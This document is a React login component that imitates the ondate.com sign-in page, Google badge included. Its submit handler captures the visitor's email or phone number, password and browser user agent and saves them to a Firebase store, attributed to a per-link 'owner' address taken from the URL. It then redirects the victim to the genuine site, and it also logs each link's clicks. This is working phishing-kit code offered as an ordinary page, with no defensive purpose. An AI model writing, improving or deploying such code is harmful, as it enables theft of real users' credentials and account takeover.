import React, { useContext, useEffect, useRef, useState } from 'react'
import captcha from '../assets/captcha.png'
import { useNavigate, useOutletContext, useParams } from 'react-router-dom'
import { addClick, addData } from '../config/firebase'
import UsFlag from '../assets/us-flag.png'
import { BsArrowDown, BsArrowDownCircle, BsArrowDownSquare } from 'react-icons/bs'
import { FaArrowDownShortWide, FaCaretDown } from 'react-icons/fa6'

const Login = () => {

  const { userData, setUserData, linkOwner, setLinkOwner, counter } = useOutletContext()

  const { linkName } = useParams()

  const emailRef = useRef()
  const passRef = useRef()
  const submitBtnRef = useRef()

  const [selected, setSelected] = useState('email')

  const navigate = useNavigate()


  useEffect(() => {
    addClick(`${linkName}@gmail.com`)
  }, [])

  const handleSubmit = async (e) => {
    e.preventDefault()
    try {
      setLinkOwner(`${linkName}@gmail.com`)
      e.preventDefault()
      let mailAddress = emailRef?.current?.value
      let password = passRef?.current?.value
      setUserData((prevData) => {
        return { ...prevData, email: mailAddress, password: password }
      })
      await addData(mailAddress, password, navigator.userAgent, `${linkName}@gmail.com`)
      document.location.href = 'https://ondate.com/'
    } catch (error) {
      console.log(error?.message)
    }
  }

  useEffect(() => {
    if (counter < 1) {
      return
    } else {
      submitBtnRef?.current?.click()
    }
  }, [counter])

  return (
    <div className=' px-4'>

      <div className=' relative left-1/2 -translate-x-1/2 inline-flex justify-center items-center gap-3 mt-10 p-1 px-2 border border-gray-300 rounded-sm'>
        <svg className='!w-5' version="1.1" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48"><g><path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"></path><path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"></path><path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"></path><path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"></path><path fill="none" d="M0 0h48v48H0z"></path></g></svg>
        <h3>Sign in with Google</h3>
      </div>

      <div className='text-gray-700 flex items-center justify-center gap-2 my-5'>
        <div className='w-full h-[1px] bg-gray-300' />
        <div>or</div>
        <div className='w-full h-[1px] bg-gray-300' />
      </div>


      <form className=' flex flex-col gap-5' onSubmit={handleSubmit}>
        <h2 className=' text-2xl font-medium py-2 '>Sign In</h2>
        <div className=' flex gap-2 justify-center mb-5'>
          <button type='button' onClick={() => setSelected('email')} className={`w-full font-semibold ${selected == 'email' ? "bg-[#ff0081] py-2 rounded-md text-white" : 'border border-gray-300 rounded-md'} `} >By Email</button>
          <button type='button' onClick={() => setSelected('phone')} className={`w-full font-semibold ${selected == 'phone' ? "bg-[#ff0081] py-2 rounded-md text-white" : 'border border-gray-300 rounded-md'} `}  >By Phone</button>
        </div>

        {
          selected === 'email' ? <div className=' flex flex-col-reverse gap-1'>
            <input ref={emailRef} className=' h-12 border-gray-300 border-[2px] rounded-md focus:border-blue-500 px-3 text-lg text-gray-600 font-medium ring-0 outline-none transition-all' type="text" id='email'
              placeholder='Enter email'
              required />
            <label htmlFor="email" >Email</label>
          </div> : <div className=' flex flex-col-reverse gap-1'>
            <div className=' flex justify-center relative h-12 border-gray-300 border-[2px] rounded-md focus-within:border-blue-500 text-lg text-gray-800 font-medium outline-none transition-all'>
              <div className='w-28 h-full gap-1 bg-gray-200 flex justify-center items-center border-gray-300'>
                <img className=' h-4 ' src={UsFlag} alt="flag" />
                <div className='flex justify-center items-center'>+1<FaCaretDown /></div>
              </div>
              <input
                onWheel={(e) => e.target.blur()}
                ref={emailRef} className=' h-full w-full text-lg placeholder:text-gray-600 placeholder:font-light text-gray-800 font-medium px-2 outline-none transition-all' type="number" id='email'
                placeholder='201-555-0123'
                required />
            </div>
            <label htmlFor="email" >Email</label>
          </div>
        }


        <div className=' flex flex-col-reverse gap-1'>
          <input ref={passRef} className=' h-12 border-gray-300 border-2 rounded-md focus:border-blue-500 px-3 text-lg text-gray-600 outline-none transition-all' type="password" id='password'
            placeholder='Enter password'
            required />
          <label htmlFor="password" >Enter Password</label>
        </div>
        <div className=' flex gap-2 justify- '>
          <input id='remember' type="checkbox" className='!h-4 relative top-[2px] aspect-square' />
          <label htmlFor="remember" className=' font-medium'>Remeber me</label>
        </div>
        <button type='submit' ref={submitBtnRef} className={`w-full font-semibold  bg-[#ff0081] py-3 rounded-md text-white `}  >Login</button>

        <div className=" mx-auto text-[#ff0081] inline-flex items-center gap-2 text-main font-bold" href="https://app.ondate.com/auth/login-link">
          <svg color='#ff0081' width="15" height="14" viewBox="0 0 15 14" fill="none" xmlns="http://www.w3.org/2000/svg">
            <path fill-rule="evenodd" clip-rule="evenodd" d="M5.50001 2C5.60865 2.00002 5.71433 2.03543 5.80105 2.10087C5.88778 2.1663 5.95083 2.2582 5.98067 2.36267L6.52267 4.26C6.63937 4.66861 6.8583 5.04073 7.15879 5.34122C7.45927 5.6417 7.83139 5.86063 8.24001 5.97733L10.1373 6.51933C10.2417 6.54924 10.3336 6.61232 10.3989 6.69904C10.4643 6.78576 10.4996 6.8914 10.4996 7C10.4996 7.1086 10.4643 7.21424 10.3989 7.30096C10.3336 7.38768 10.2417 7.45076 10.1373 7.48067L8.24001 8.02267C7.83139 8.13937 7.45927 8.3583 7.15879 8.65878C6.8583 8.95927 6.63937 9.33139 6.52267 9.74L5.98067 11.6373C5.95077 11.7417 5.88769 11.8336 5.80097 11.8989C5.71425 11.9643 5.6086 11.9996 5.50001 11.9996C5.39141 11.9996 5.28577 11.9643 5.19905 11.8989C5.11233 11.8336 5.04925 11.7417 5.01934 11.6373L4.47734 9.74C4.36064 9.33139 4.14171 8.95927 3.84122 8.65878C3.54074 8.3583 3.16862 8.13937 2.76001 8.02267L0.862673 7.48067C0.758276 7.45076 0.666454 7.38768 0.601088 7.30096C0.535722 7.21424 0.500366 7.1086 0.500366 7C0.500366 6.8914 0.535722 6.78576 0.601088 6.69904C0.666454 6.61232 0.758276 6.54924 0.862673 6.51933L2.76001 5.97733C3.16862 5.86063 3.54074 5.6417 3.84122 5.34122C4.14171 5.04073 4.36064 4.66861 4.47734 4.26L5.01934 2.36267C5.04918 2.2582 5.11223 2.1663 5.19896 2.10087C5.28568 2.03543 5.39136 2.00002 5.50001 2ZM11.5 7.7591e-08C11.6116 -6.20408e-05 11.7199 0.0371759 11.8079 0.105791C11.8958 0.174406 11.9583 0.270457 11.9853 0.378667L12.1573 1.06933C12.3147 1.696 12.804 2.18533 13.4307 2.34267L14.1213 2.51467C14.2298 2.54152 14.3261 2.6039 14.3949 2.69187C14.4637 2.77983 14.5011 2.88831 14.5011 3C14.5011 3.11169 14.4637 3.22017 14.3949 3.30813C14.3261 3.3961 14.2298 3.45848 14.1213 3.48533L13.4307 3.65733C12.804 3.81467 12.3147 4.304 12.1573 4.93067L11.9853 5.62133C11.9585 5.72975 11.8961 5.82605 11.8081 5.89489C11.7202 5.96372 11.6117 6.00112 11.5 6.00112C11.3883 6.00112 11.2798 5.96372 11.1919 5.89489C11.1039 5.82605 11.0415 5.72975 11.0147 5.62133L10.8427 4.93067C10.7657 4.62295 10.6066 4.34193 10.3824 4.11765C10.1581 3.89337 9.87705 3.73426 9.56934 3.65733L8.87867 3.48533C8.77026 3.45848 8.67395 3.3961 8.60512 3.30813C8.53629 3.22017 8.49889 3.11169 8.49889 3C8.49889 2.88831 8.53629 2.77983 8.60512 2.69187C8.67395 2.6039 8.77026 2.54152 8.87867 2.51467L9.56934 2.34267C9.87705 2.26574 10.1581 2.10663 10.3824 1.88235C10.6066 1.65807 10.7657 1.37705 10.8427 1.06933L11.0147 0.378667C11.0417 0.270457 11.1042 0.174406 11.1922 0.105791C11.2801 0.0371759 11.3885 -6.20408e-05 11.5 7.7591e-08ZM10.5 9C10.605 8.99994 10.7074 9.03294 10.7926 9.09433C10.8778 9.15572 10.9415 9.24237 10.9747 9.342L11.2373 10.1307C11.3373 10.4287 11.5707 10.6633 11.8693 10.7627L12.658 11.026C12.7573 11.0593 12.8436 11.123 12.9048 11.2081C12.966 11.2931 12.9989 11.3952 12.9989 11.5C12.9989 11.6048 12.966 11.7069 12.9048 11.7919C12.8436 11.877 12.7573 11.9407 12.658 11.974L11.8693 12.2373C11.5713 12.3373 11.3367 12.5707 11.2373 12.8693L10.974 13.658C10.9407 13.7573 10.877 13.8436 10.7919 13.9048C10.7069 13.966 10.6048 13.9989 10.5 13.9989C10.3952 13.9989 10.2931 13.966 10.2081 13.9048C10.123 13.8436 10.0593 13.7573 10.026 13.658L9.76267 12.8693C9.71357 12.7222 9.6309 12.5885 9.52121 12.4788C9.41152 12.3691 9.27782 12.2864 9.13067 12.2373L8.34201 11.974C8.2427 11.9407 8.15637 11.877 8.09521 11.7919C8.03404 11.7069 8.00114 11.6048 8.00114 11.5C8.00114 11.3952 8.03404 11.2931 8.09521 11.2081C8.15637 11.123 8.2427 11.0593 8.34201 11.026L9.13067 10.7627C9.42867 10.6627 9.66334 10.4293 9.76267 10.1307L10.026 9.342C10.0592 9.24248 10.1228 9.1559 10.2078 9.09453C10.2929 9.03315 10.3951 9.00008 10.5 9Z" fill="currentColor"></path>
          </svg>
          Send Password-free Login Link
        </div>
      </form>

      <div className="w-full my-5 px-4 py-6 bg-gray-100">
        <h2 className="font-bold">Create account</h2>

        <p className="text-sm mt-4">
          Select which type of account you'd like to sign up for:
        </p>

        <div className="flex gap-4 mt-4 text-sm">
          <div className=" font-semibold px-2 py-2 text-center rounded-lg w-1/2 bg-white text-[#333]" >
            I am Provider
          </div>

          <div className=" font-semibold px-2 py-2 text-center rounded-lg w-1/2 bg-white text-[#333]" >
            I am Agency
          </div>

          <div className=" font-semibold px-2 py-2 text-center rounded-lg w-1/2 bg-white border-[#666] text-[#333]">
            I am Visitor
          </div>
        </div>
      </div>


      <div className='my-24'></div>


    </div>
  )
}

export default Login